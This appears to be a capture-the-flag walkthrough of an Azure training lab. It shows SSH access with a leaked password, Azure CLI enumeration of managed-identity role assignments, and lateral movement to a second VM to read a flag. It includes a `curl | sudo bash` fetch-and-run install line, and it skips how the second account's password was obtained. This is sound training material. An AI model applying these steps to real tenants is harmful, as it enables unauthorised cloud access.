# Defending Azure: Hoppity Hop

In this challenge, as a cloud pentester, you will recon and attack an Azure tenant to see if you can discover the attack path.

**Rules of Engagement (ROE)**

Even if you can after successful privilege escalation or lateral movement:

- Do NOT create additional users
- Do NOT modify existing users
- Do NOT tamper with this Azure tenant by any means
- This is a shared training tenant, and hence, respect the integrity of the environment
- Leave it as you found it

**Lab Scenario**

- During the reconnaissance, you came across a password: `WhereIsMyMind$#@!`
- You don't know much about which permissions you have on the Azure Portal
- You don't know much about which resources you can access on the Azure Portal
- All you have is a compromised password
- Which attack path(s) can you discover and how will you exploit them?

**Answer the questions below**

> What is the flag?
> 

In the Azure portal's **All resources** view, we can see both `LinuxVM` and `LinuxVM1`.

<img width="1206" height="657" alt="image" src="https://github.com/user-attachments/assets/bca487bc-296f-42f1-bbfb-deee89162b3a" />


Opening the VM's **Connect** blade reveals the SSH username in the connection string alongside its public IP (`20.106.129.186`).

<img width="1089" height="821" alt="image 1" src="https://github.com/user-attachments/assets/71935ece-9500-4c17-a767-da351eda2a53" />


So, we now have a username `azureuser` and a password from the reconnaissance from the scenario.

```bash
azureuser: WhereIsMyMind$#@!
```

Connect and gain access to the VM.

```
ssh azureuser@20.106.129.186
```

Checking `LinuxVM1` reveals a different SSH connection string using the `tyler` account, which has a separate password and isn't accessible via SSH with the credentials we have.

<img width="1089" height="821" alt="image 2" src="https://github.com/user-attachments/assets/ed1ec24b-7431-4e4b-a9d9-6b1850b0114a" />


we can use the Azure CLI on the compromised VM to enumerate the target and tenant, looking for paths to escalate privileges or pivot laterally.

I did an SSH login as `azureuser` to `20.106.129.186`, accepting the host key to gain access to the VM.

```bash
root@burak burak]# ssh azureuser@20.106.129.186
The authenticity of host '20.106.129.186 (20.106.129.186)' can't be established.
ED25519 key fingerprint is: SHA256:XrP5SRLnhhGb/cqHcBDn6rBi+xafE379fmJJ1jLSveQ
azureuser@20.106.129.186's password: 

 System information as of Thu Dec 31 08:42:48 UTC 2026

  System load:  0.2               Processes:             126
  Usage of /:   6.5% of 28.02GB   Users logged in:       0
  Memory usage: 30%               IPv4 address for eth0: 10.0.0.
```

I checked the current user's identity and ran Microsoft's installer script with `sudo` to install the Azure CLI on `LinuxVM`.

Next, verify the CLI is installed and sign in (for example, `az --version` and `az login --identity` if a managed identity is attached, or `az login` otherwise) so you can start enumerating the environment.

```bash
azureuser@LinuxVM:~$ id
uid=1000(azureuser) gid=1000(azureuser) groups=1000(azureuser),4(adm),24(cdrom),27(sudo),30(dip),105(lxd)

azureuser@LinuxVM:~$ curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash

Processing triggers for libc-bin (2.39-0ubuntu8.13) ...
Scanning processes...                                    
Restarting services...
```

I started by authenticating the Linux VM to Azure using its system-assigned managed identity, then listed its resource group and virtual machines.

```bash
azureuser@LinuxVM:~$ az login --identity
[
  {
    "environmentName": "AzureCloud",
    "homeTenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
    "id": "9ba30264-f77a-4d45-bd2a-c8f5273959f6",
    "isDefault": true,
    "managedByTenants": [],
    "name": "Az-Subs-Challenges-Labs",
    "state": "Enabled",
    "tenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
    "user": {
      "assignedIdentityInfo": "MSI",
      "name": "systemAssignedIdentity",
      "type": "servicePrincipal"
    }
  }
]

azureuser@LinuxVM:~$ az group list -o table
Name               Location    Status
-----------------  ----------  ---------
rg-vmlab-12312730  eastus      Succeeded

azureuser@LinuxVM:~$ az vm list -g rg-vmlab-12312730 -o table
Name      ResourceGroup      Location
--------  -----------------  ----------
LinuxVM   rg-vmlab-12312730  eastus
LinuxVM1  rg-vmlab-12312730  eastus
```

I inspected the managed identity configuration of both VMs, checked the resource group's RBAC role assignments, and listed the resources in `rg-vmlab-12312730`.

```bash
azureuser@LinuxVM:~$ az vm show -g rg-vmlab-12312730 -n LinuxVM --query identity
{
  "principalId": "54c2994d-9c80-4a14-a951-8919c08da28f",
  "tenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
  "type": "SystemAssigned"
}

azureuser@LinuxVM:~$ az vm show -g rg-vmlab-12312730 -n LinuxVM1 --query identity

azureuser@LinuxVM:~$ az role assignment list -g rg-vmlab-12312730 --query "[].{Role:roleDefinitionName, Principal:principalId, Type:principalType, Scope:scope}" -o table
Role                        Principal                             Type              Scope
--------------------------  ------------------------------------  ----------------  ------------------------------------------------------------------------------------
Virtual Machine User Login  a3441141-d54a-4459-bd50-51ad0e41b37e  User              /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730
Reader                      54c2994d-9c80-4a14-a951-8919c08da28f  ServicePrincipal  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730

azureuser@LinuxVM:~$ az vm show -g rg-vmlab-12312730 -n LinuxVM1 --query "{identity:identity}" -o json
{
  "identity": null
}

azureuser@LinuxVM:~$ az resource list -g rg-vmlab-12312730 -o table
Name                                                ResourceGroup      Location    Type                                          Status
--------------------------------------------------  -----------------  ----------  --------------------------------------------  ---------
LinuxVMPublicIP                                     rg-vmlab-12312730  eastus      Microsoft.Network/publicIPAddresses           Succeeded
LinuxVM1PublicIP                                    rg-vmlab-12312730  eastus      Microsoft.Network/publicIPAddresses           Succeeded
LinuxVMNSG                                          rg-vmlab-12312730  eastus      Microsoft.Network/networkSecurityGroups       Succeeded
LinuxVM1VNET                                        rg-vmlab-12312730  eastus      Microsoft.Network/virtualNetworks             Succeeded
LinuxVMVNET                                         rg-vmlab-12312730  eastus      Microsoft.Network/virtualNetworks             Succeede
```

I filtered the role assignments for `LinuxVM`'s system-assigned managed identity on `rg-vmlab-12312730`, confirming it holds a `Reader` role at that scope.

```bash
azureuser@LinuxVM:~$ az role assignment list \
  --assignee 54c2994d-9c80-4a14-a951-8919c08da28f \
  --scope /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12312730 \
  -o table
Principal                             Role    Scope
------------------------------------  ------  ------------------------------------------------------------------------------------
6ab36481-cc0f-437a-8458-7e2542075691  Reader  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730
```

I stored `LinuxVM`'s principal ID, subscription ID, and resource group in shell variables and re-ran the scoped `az role assignment list` query, confirming the same `Reader` assignment on `rg-vmlab-12312730`  

```bash
azureuser@LinuxVM:~$ PRINCIPAL_ID="54c2994d-9c80-4a14-a951-8919c08da28f"
SUB_ID="9ba30264-f77a-4d45-bd2a-c8f5273959f6"
RG="rg-vmlab-12312730"

az role assignment list \
  --assignee "$PRINCIPAL_ID" \
  --scope "/subscriptions/$SUB_ID/resourceGroups/$RG" \
  -o table
Principal                             Role    Scope
------------------------------------  ------  ------------------------------------------------------------------------------------
6ab36481-cc0f-437a-8458-7e2542075691  Reader  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730
```

I retrieved the full JSON details of `LinuxVM`'s `Reader` role assignment on `rg-vmlab-12312730`, confirming the `principalId` matches `54c2994d-9c80-4a14-a951-8919c08da28f` and showing its creation timestamp (`2026-12-31T08:39:10Z`) and the `principalName` field (`6ab36481-cc0f-437a-8458-7e2542075691`) that the table view displayed.

```bash
azureuser@LinuxVM:~$ az role assignment list \
  --assignee 54c2994d-9c80-4a14-a951-8919c08da28f \
  --scope /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12312730
[
  {
    "createdBy": "157eee89-e481-4aa4-ab21-216c48a30b68",
    "createdOn": "2026-12-31T08:39:10.136948+00:00",
    "id": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730/providers/Microsoft.Authorization/roleAssignments/cf5f2f2d-a7b5-5b2c-998d-579a60afb3b3",
    "name": "cf5f2f2d-a7b5-5b2c-998d-579a60afb3b3",
    "principalId": "54c2994d-9c80-4a14-a951-8919c08da28f",
    "principalName": "6ab36481-cc0f-437a-8458-7e2542075691",
    "principalType": "ServicePrincipal",
    "resourceGroup": "rg-vmlab-12312730",
    "roleDefinitionId": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/providers/Microsoft.Authorization/roleDefinitions/acdd72a7-3385-48ef-bd42-f606fba81ae7",
    "roleDefinitionName": "Reader",
    "scope": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730",
    "type": "Microsoft.Authorization/roleAssignments",
    "updatedBy": "157eee89-e481-4aa4-ab21-216c48a30b68",
    "updatedOn": "2026-12-31T08:39:10.136948+00:00"
  }
]
```

I listed the RBAC role assignments for `rg-vmlab-12312730` with a custom `--query` projection (which dropped `Name` in the table output because `principalName` was empty for these entries), confirming `Virtual Machine User Login` for a user and `Reader` for `LinuxVM`'s service principal identity.

```bash
azureuser@LinuxVM:~$ az role assignment list \
  --scope /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12312730 \
  --query "[].{Role:roleDefinitionName, Principal:principalId, Name:principalName, Type:principalType}" \
  -o table
Role                        Principal                             Type
--------------------------  ------------------------------------  ----------------
Virtual Machine User Login  a3441141-d54a-4459-bd50-51ad0e41b37e  User
Reader                      54c2994d-9c80-4a14-a951-8919c08da28f  ServicePrincipal
```

I rechecked the RBAC role assignments and resources in `rg-vmlab-12312730`, hit a "Subscription not found" error querying a different subscription/resource group (`rg-10317041`), and then inspected `LinuxVM1`'s `CustomScriptExtension` (confirming it succeeded, before querying its `instanceView.statuses`).

```bash
azureuser@LinuxVM:~$ az role assignment list \
  --scope /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12312730 \
  --query "[].{Role:roleDefinitionName, Principal:principalId, Name:principalName, Type:principalType}" \
  -o table
Role                        Principal                             Type
--------------------------  ------------------------------------  ----------------
Virtual Machine User Login  a3441141-d54a-4459-bd50-51ad0e41b37e  User
Reader                      54c2994d-9c80-4a14-a951-8919c08da28f  ServicePrincipal
azureuser@LinuxVM:~$ az resource list -g rg-vmlab-12312730 -o table
Name                                                ResourceGroup      Location    Type                                          Status
--------------------------------------------------  -----------------  ----------  --------------------------------------------  ---------
LinuxVMPublicIP                                     rg-vmlab-12312730  eastus      Microsoft.Network/publicIPAddresses           Succeeded
LinuxVM1PublicIP                                    rg-vmlab-12312730  eastus      Microsoft.Network/publicIPAddresses           Succeeded
LinuxVMNSG                                          rg-vmlab-12312730  eastus      Microsoft.Network/networkSecurityGroups       Succeeded
LinuxVM1VNET                                        rg-vmlab-12312730  eastus      Microsoft.Network/virtualNetworks             

azureuser@LinuxVM:~$ az role assignment list --assignee 5929a124-f169-4e45-aee6-8f776b149771 --scope /subscriptions/1746294a-5aa8-4cbb-82a4-11e731b20942/resourceGroups/rg-10317041
Subscription '1746294a-5aa8-4cbb-82a4-11e731b20942' not found. Check the spelling and casing and try again.
azureuser@LinuxVM:~$ az vm extension show \
  -g rg-vmlab-12312730 \
  --vm-name LinuxVM1 \
  --name CustomScriptExtension
{
  "autoUpgradeMinorVersion": true,
  "id": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12312730/providers/Microsoft.Compute/virtualMachines/LinuxVM1/extensions/CustomScriptExtension",
  "location": "eastus",
  "name": "CustomScriptExtension",
  "provisioningState": "Succeeded",
  "publisher": "Microsoft.Azure.Extensions",
  "resourceGroup": "rg-vmlab-12312730",
  "settings": {},
  "tags": {
    "labId": "12312730",
    "managedBy": "vmrooms",
    "room": "azhoppityhop"
  },
  "type": "Microsoft.Compute/virtualMachines/extensions",
  "typeHandlerVersion": "2.1",
  "typePropertiesType": "CustomScript"
}
azureuser@LinuxVM:~$ az vm extension show \
  -g rg-vmlab-12312730 \
  --vm-name LinuxVM1 \
  --name CustomScriptExtension \
  --query "instanceView.statuses"
```

I broadened the RBAC check with `--all` uncovering that `LinuxVM`'s managed identity actually has **Virtual Machine Contributor** directly on `LinuxVM1` then pulled the public/private IPs for both VMs and confirmed `LinuxVM1NSG` allows inbound SSH (TCP 22).

```bash
azureuser@LinuxVM:~$ az role assignment list --all \
  --query "[].{Role:roleDefinitionName, Principal:principalId, Type:principalType, Scope:scope}" \
  -o table
Role                         Principal                             Type              Scope
---------------------------  ------------------------------------  ----------------  -----------------------------------------------------------------------------------------------------------------------------------------
Virtual Machine User Login   a3441141-d54a-4459-bd50-51ad0e41b37e  User              /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730
Reader                       54c2994d-9c80-4a14-a951-8919c08da28f  ServicePrincipal  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730
Virtual Machine Contributor  54c2994d-9c80-4a14-a951-8919c08da28f  ServicePrincipal  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730/providers/Microsoft.Compute/virtualMachines/LinuxVM1

azureuser@LinuxVM:~$ az vm list-ip-addresses -g rg-vmlab-12312730 -o table
az network nsg rule list -g rg-vmlab-12312730 --nsg-name LinuxVM1NSG -o table
VirtualMachine    PublicIPAddresses    PrivateIPAddresses
----------------  -------------------  --------------------
LinuxVM1          20.163.153.225       10.0.0.4
LinuxVM           20.106.129.186       10.0.0.4
Name               ResourceGroup      Priority    SourcePortRanges    SourceAddressPrefixes    SourceASG    Access    Protocol    Direction    DestinationPortRanges    DestinationAddressPrefixes    DestinationASG
-----------------  -----------------  ----------  ------------------  -----------------------  -----------  --------  ----------  -----------  -----------------------  ----------------------------  ----------------
default-allow-ssh  rg-vmlab-12312730  1000        *                   *                        None         Allow     Tcp         Inbound      22                       *                             None
```

I verified the active Azure account and resource-group role assignments, then cleared the session and started an interactive device-code login (`az account clear && az login`).

```bash
azureuser@LinuxVM:~$ az account show --query "{name:name, id:id, tenantId:tenantId}" -o table
Name                     TenantId
-----------------------  ------------------------------------
Az-Subs-Challenges-Labs  91716a9a-f8ff-490f-8f3a-f2e6da6e1165
azureuser@LinuxVM:~$ az role assignment list \
  --resource-group rg-vmlab-12312730 \
  --query "[].{role:roleDefinitionName, id:roleDefinitionId, scope:scope}" \
  -o table
Role                        Scope
--------------------------  ------------------------------------------------------------------------------------
Virtual Machine User Login  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730
Reader                      /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12312730

azureuser@LinuxVM:~$ az account clear && az login
To sign in, use a web browser to open the page https://login.microsoft.com/device and enter the code FMMY2TN6C to authenticate.
```

I started a device-code Azure login (`az login --use-device-code`) on `LinuxVM`, where the CLI listed the `Az-Subs-Challenges-Labs` subscription under the `THM-B2C` tenant and prompted for a selection. 

<img width="895" height="239" alt="image 3" src="https://github.com/user-attachments/assets/ec9482a5-2209-4178-b827-6d96e94b6545" />

<img width="891" height="377" alt="image 4" src="https://github.com/user-attachments/assets/1b3dfc8d-478c-4905-b63b-e81093fa7f74" />


I SSH'd into `LinuxVM1` (`20.163.153.225`) as `tyler`, landing on an Ubuntu 24.04.5 LTS shell.

```bash
azureuser@LinuxVM:~$ ssh tyler@20.163.153.225
tyler@20.163.153.225's password: 
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 7.0.0-1020-azure x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Thu Dec 31 09:22:46 UTC 2026

  System load:  0.14              Processes:             124
  Usage of /:   6.6% of 28.02GB   Users logged in:       0
  Memory usage: 30%               IPv4 address for eth0: 10.0.0.4
  Swap usage:   0%

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status

The list of available updates is more than a week old.
To check for new updates run: sudo apt update

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.
```

<img width="891" height="569" alt="image 5" src="https://github.com/user-attachments/assets/baa2be6d-25f2-4d04-9dfb-ac09ef35144f" />


I listed your home directory on `LinuxVM1`, ran a `find` search for flag files (finding `/home/tyler/flag.txt`), and printed its contents (`THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}`).

```bash

tyler@LinuxVM1:~$ ls -la ~
find ~ /home /tmp /var /opt /etc -iname "*flag*" -o -iname "*user.txt*" -o -iname "*root.txt*" 2>/dev/null
total 32
drwxr-x--- 4 tyler tyler 4096 Dec 31 09:26 .
drwxr-xr-x 3 root  root  4096 Dec 31 08:39 ..
-rw-r--r-- 1 tyler tyler  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 tyler tyler 3771 Mar 31  2024 .bashrc
drwx------ 2 tyler tyler 4096 Dec 31 09:22 .cache
-rw-r--r-- 1 tyler tyler  807 Mar 31  2024 .profile
drwx------ 2 tyler tyler 4096 Dec 31 08:39 .ssh
-rw-r--r-- 1 tyler tyler    0 Dec 31 09:26 .sudo_as_admin_successful
-rw-r--r-- 1 root  root    42 Dec 31 08:39 flag.txt
/home/tyler/flag.txt
/home/tyler/flag.txt
tyler@LinuxVM1:~$ cat flag.txt
THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}

```
<img width="854" height="238" alt="image 6" src="https://github.com/user-attachments/assets/89121da6-a8cc-4217-835a-f718a20baf67" />
